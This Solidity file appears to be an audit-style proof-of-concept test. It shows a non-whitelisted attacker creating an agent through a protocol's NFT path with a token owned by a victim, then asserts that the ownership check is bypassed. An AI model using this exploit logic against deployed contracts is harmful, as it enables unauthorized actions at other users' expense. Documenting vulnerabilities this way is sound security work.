// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        address victim = address(0xB0B);

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);

        // Normal protocol setup: admin configures the NFT contract used_576_L01_r1 by the NFT agent path.
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
        assertEq(nft.ownerOf(1), victim, "victim should own NFT");

        bytes32 pid = keccak256("attacker-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFTWithoutOwnership", address(blueprint), data);
        assertTrue(ok, "bypass failed: non-owner could not create agent via NFT path");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created for attacker"
        );
    }
}
